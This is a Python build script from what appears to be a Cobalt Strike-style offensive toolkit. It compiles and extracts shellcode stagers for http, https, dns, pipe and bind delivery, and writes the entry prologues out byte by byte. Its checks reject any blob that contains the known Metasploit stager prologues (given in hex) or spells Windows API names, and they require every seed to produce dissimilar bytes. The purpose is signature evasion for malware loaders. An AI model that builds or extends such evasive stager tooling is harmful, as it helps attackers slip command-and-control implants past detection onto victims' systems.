# -*- coding: utf-8 -*-
"""build.py - compile our stagers and take the code out of the objects.

For every protocol of the architecture and every seed: write hashes.h for
the seed (hashes.py), compile stagers/core.c to a plain COFF object, take
the code out exactly as the team server takes the loader out of its object
(coff.py = pe/OBJExecutableSimple), put the entry prologue in front, check
the result, and write <proto>.<arch>.s<seed>.bin plus a line in
manifest.txt.

    x64:  58                 pop rax           the launcher's return address,
          48 83 E4 F0        and rsp, -16      kept while the stack is lined
          50                 push rax          up for WinINet (the launcher's
          E8 xx xx xx xx     call stg_entry    alignment is not ours to choose)
          C3                 ret
    x86:  E8 xx xx xx xx     call stg_entry    (no alignment on x86; the call
          C2 04 00           ret 4             puts a return address in front of
                                               whatever the launcher pushed,
                                               and stg_entry only compares
                                               its argument with the re-entry
                                               magic)

A build is red when
  - the object breaks a rule of the extraction (coff.py): a relocation that
    is not REL32 inside the code, a data section with bytes in it, ...
  - stg_entry is not in the code, or is reached by an absolute reference
  - the code is longer than --wall bytes
  - a blob starts like, or contains, the two Metasploit prologues the
    official stagers are known by, or spells an API or module name
  - two builds of one seed do not give the same bytes
  - two seeds of one stager are more alike than --max-sim (Dice over 4-byte
    shingles: 1.0 is the same bytes)

usage:
  build.py --arch x64|x86 --out DIR [--toolchain msvc|zig] [--seeds 0 1 ..]
           [--protos http https ..] [--wall 2048] [--max-sim 0.75] [--zig PATH]

--toolchain msvc is what CI runs (cl, /O1, the udrl job's flags). zig is for
a machine without MSVC: clang with MinGW headers, sizes to compare by and
blobs the self-test can run, but they are not what ships - the numbers
differ from MSVC's. exit 0 = every blob written and clean, 1 = not.
"""
import argparse
import hashlib
import shutil
import struct
import subprocess
import sys
from pathlib import Path

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))
import coff  # noqa: E402
import hashes  # noqa: E402

ZIG_DEFAULT = Path(r"C:\Users\Administrator\Desktop\cobaltstrike\_vendor\ziglang\ziglang\zig.exe")
TARGET = {"x64": "x86_64-windows-gnu", "x86": "x86-windows-gnu"}
# the define each protocol file is compiled with, and which architectures
# have it (dns and pipe are x86 only, as the official stagers were)
PROTOS = {"http": ("STG_PROTO_HTTP", "x64 x86"), "https": ("STG_PROTO_HTTPS", "x64 x86"),
          "dns": ("STG_PROTO_DNS", "x86"), "pipe": ("STG_PROTO_PIPE", "x86"),
          "bind": ("STG_PROTO_BIND", "x64 x86")}
# the file core.c includes for each protocol (https is http.c once more)
SOURCE = {"http": "http.c", "https": "http.c", "dns": "dns.c", "pipe": "pipe.c", "bind": "bind.c"}
ENTRY = {"x64": ["stg_entry"], "x86": ["_stg_entry", "stg_entry", "_stg_entry@4"]}
# what stands in front of the code and behind the call: (front, back)
#   x64: pop rax / and rsp,-16 / push rax / push rax / call / ret 8. The
#        thread starts with the one return address on the stack (rsp % 16 ==
#        8). At a function's first instruction rsp % 16 has to be 8 again -
#        the caller's rsp is 16-aligned and the call pushed the address - so
#        the call happens with rsp % 16 == 0, on a second copy of the return
#        address (the first one is the way back: ret 8 pops it and steps
#        over the copy, and the launcher has its stack as it left it). A
#        first version called with rsp % 16 == 8: the entry ran with it == 0
#        and the first Win32 call that used an aligned SSE load of the stack
#        (movaps in ntdll!RtlDosApplyFileIsolationRedirection_Ustr, inside
#        LoadLibraryA) faulted with 0xc0000005.
#   x86: call / ret 4. The thread starts with [esp] = the launcher's return
#        address and [esp+4] = its argument; stg_entry is __cdecl with one
#        argument, which the call makes the launcher's return address (it is
#        compared with the re-entry magic and with nothing else), and the
#        ret 4 hands the launcher its stack the way a thread's __stdcall
#        entry does.
PROLOGUE = {"x64": (b"\x58\x48\x83\xE4\xF0\x50\x50", b"\xC2\x08\x00"), "x86": (b"", b"\xC2\x04\x00")}
# the Metasploit shellcode the official stagers are made of
MSF = [bytes.fromhex("fc e8 89 00 00 00 60 89 e5 31 d2 64"),
       bytes.fromhex("fc 48 83 e4 f0 e8 c8 00 00 00 41 51")]
# what must not be spelled anywhere in a blob
NAMES = [m.encode() for m in hashes.APIS] + [f.encode() for fs in hashes.APIS.values() for f in fs] + [b"kernel32", b"KERNEL32"]


def compile_one(toolchain, zig, arch, work, seed, define):
    obj = work / "core.obj"
    work_h = str(work)
    if toolchain == "msvc":
        cmd = ["cl", "/nologo", "/W3", "/O1", "/GS-", "/Zl", "/Gy-", "/c",
               "/DSTG_SEED=%d" % seed, "/D%s=1" % define, "/I" + work_h,
               "/Fo" + str(obj), "/Fa" + str(work / "core.asm"), str(HERE / "core.c")]
    else:
        cmd = [str(zig), "cc", "-target", TARGET[arch], "-c", "-Os", "-fno-stack-protector",
               "-fno-asynchronous-unwind-tables", "-fno-unwind-tables",
               "-DSTG_SEED=%d" % seed, "-D%s=1" % define, "-I" + work_h,
               "-o", str(obj), str(HERE / "core.c")]
    r = subprocess.run(cmd, cwd=str(HERE), capture_output=True, text=True, errors="replace")
    if r.returncode != 0 or not obj.exists():
        return None, "compile failed (%s):\n%s%s" % (toolchain, r.stdout[-3000:], r.stderr[-3000:])
    return obj.read_bytes(), None


def make_blob(obj, arch):
    """the code with its REL32 references fixed, behind the prologue"""
    r = coff.extract(obj, arch)
    problems = list(r["problems"])
    code = bytearray(r["code"])
    entry = None
    for name in ENTRY[arch]:
        if name in r["symbols"]:
            entry = r["symbols"][name]
            break
    if entry is None:
        problems.append("stg_entry is not in the code section")
        return None, problems, r, None
    # stg_entry must be reached by a REL32 reference from the prologue: its
    # own offset is enough for that, but it has to sit inside the code
    if entry >= len(code):
        problems.append("stg_entry is at %#x, past the end of the code" % entry)
    # What is behind stg_entry is its way back to whoever started the thread,
    # for the cases that end with a number instead of the stage (no
    # configuration, kernel32 not found): the launcher called the first byte
    # the way a thread is called, and this returns exactly as that call
    # expects (PROLOGUE above has the two, instruction by instruction).
    # rel32: the entry sits `post` bytes + its own offset behind the end of
    # the call, the part of the prologue in front of the call being on both
    # sides of that difference
    pre, post = PROLOGUE[arch]
    prologue = pre + b"\xE8" + struct.pack("<i", entry + len(post)) + post
    return bytes(prologue) + bytes(code), problems, r, entry


def shingles(b, n=4):
    return set(b[i:i + n] for i in range(len(b) - n + 1))


def dice(a, b):
    sa, sb = shingles(a), shingles(b)
    return 2.0 * len(sa & sb) / (len(sa) + len(sb)) if sa and sb else 0.0


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--arch", required=True, choices=["x64", "x86"])
    ap.add_argument("--out", required=True)
    ap.add_argument("--toolchain", default="msvc", choices=["msvc", "zig"])
    ap.add_argument("--seeds", nargs="*", type=int, default=hashes.SEEDS)
    ap.add_argument("--protos", nargs="*")
    ap.add_argument("--wall", type=int, default=2048)
    ap.add_argument("--max-sim", type=float, default=0.75)
    ap.add_argument("--zig", default=str(ZIG_DEFAULT))
    a = ap.parse_args()
    # absolute: the compiler runs with stagers/ as its working directory, and
    # its include and output paths are handed over as they are written here
    # (the first CI round gave cl a relative /I from the repository's root:
    # "Cannot open include file: 'hashes.h'")
    here = Path(a.out).resolve()
    work = here / "_work"
    work.mkdir(parents=True, exist_ok=True)
    protos = a.protos or [p for p, (_d, archs) in PROTOS.items()
                          if a.arch in archs and (HERE / SOURCE[p]).exists()]

    blobs, bad, report = {}, 0, []
    for proto in protos:
        define, archs = PROTOS[proto]
        if a.arch not in archs:
            report.append("%s.%s: not an %s stager" % (proto, a.arch, a.arch))
            bad += 1
            continue
        made = {}
        for seed in a.seeds:
            name = "%s.%s.s%d" % (proto, a.arch, seed)
            outs = []
            for attempt in (1, 2):
                w = work / (name if attempt == 1 else name + ".again")
                if w.exists():
                    shutil.rmtree(str(w))
                w.mkdir(parents=True)
                open(str(w / "hashes.h"), "w", newline="\n").write(hashes.header(hashes.params(seed)))
                obj, err = compile_one(a.toolchain, a.zig, a.arch, w, seed, define)
                if err:
                    report.append("%s: %s" % (name, err))
                    bad += 1
                    break
                blob, problems, info, entry = make_blob(obj, a.arch)
                if problems or blob is None:
                    report.append("%s: the code cannot be used:\n   %s" % (name, "\n   ".join(problems)))
                    bad += 1
                    break
                outs.append((blob, info, entry, w))
            if len(outs) != 2:
                continue
            blob, info, entry, w = outs[0]
            if outs[0][0] != outs[1][0]:
                report.append("%s: two builds differ (%d and %d bytes) - the build is not reproducible"
                              % (name, len(outs[0][0]), len(outs[1][0])))
                bad += 1
                continue
            shutil.rmtree(str(outs[1][3]))
            code = len(info["code"])
            notes = []
            if len(blob) > a.wall:
                report.append("%s: %d bytes, over the wall of %d" % (name, len(blob), a.wall))
                bad += 1
            for m in MSF:
                if blob.startswith(m) or m in blob:
                    report.append("%s: carries a Metasploit prologue (%s)" % (name, m.hex(" ")))
                    bad += 1
            for n in NAMES:
                if n in blob:
                    report.append("%s: spells %r" % (name, n.decode()))
                    bad += 1
            for n in info["notes"]:
                notes.append(n)
            made[seed] = blob
            blobs[name] = dict(blob=blob, proto=proto, seed=seed, code=code, entry=entry, sha=hashlib.sha256(blob).hexdigest())
            report.append("%-16s %4d bytes (code %d + prologue %d, entry at %d of the code; %d relocations)%s"
                          % (name, len(blob), code, len(blob) - code, entry, info["relocs"],
                             ("   note: " + "; ".join(notes)) if notes else ""))
        # how much two seeds of one stager have in common
        seeds = sorted(made)
        worst = 0.0
        for i, s1 in enumerate(seeds):
            for s2 in seeds[i + 1:]:
                d = dice(made[s1], made[s2])
                worst = max(worst, d)
                report.append("   %s: seed %d against seed %d alike %.2f" % (proto, s1, s2, d))
        if len(seeds) >= 2 and worst > a.max_sim:
            report.append("%s.%s: two seeds are alike %.2f, more than %.2f" % (proto, a.arch, worst, a.max_sim))
            bad += 1

    if bad:
        print("\n".join(report))
        print("\nFAIL - %d problem(s); nothing written to %s" % (bad, here))
        return 1
    lines = ["# file\tproto\tarch\tseed\tmagic0\tmagic1\tcode\tsha256\t(stagers/build.py, %s)" % a.toolchain]
    for name in sorted(blobs):
        b = blobs[name]
        p = hashes.params(b["seed"])
        (here / (name + ".bin")).write_bytes(b["blob"])
        lines.append("%s.bin\t%s\t%s\t%d\t%08x\t%08x\t%d\t%s"
                     % (name, b["proto"], a.arch, b["seed"], p.magic0, p.magic1, b["code"], b["sha"]))
    (here / "manifest.txt").write_text("\n".join(lines) + "\n", newline="\n", encoding="utf-8")
    print("\n".join(report))
    print("\nOK - %d stagers written to %s (%s):" % (len(blobs), here, a.toolchain))
    for name in sorted(blobs):
        print("   %-16s %5d bytes" % (name + ".bin", len(blobs[name]["blob"])))
    return 0


if __name__ == "__main__":
    sys.exit(main())
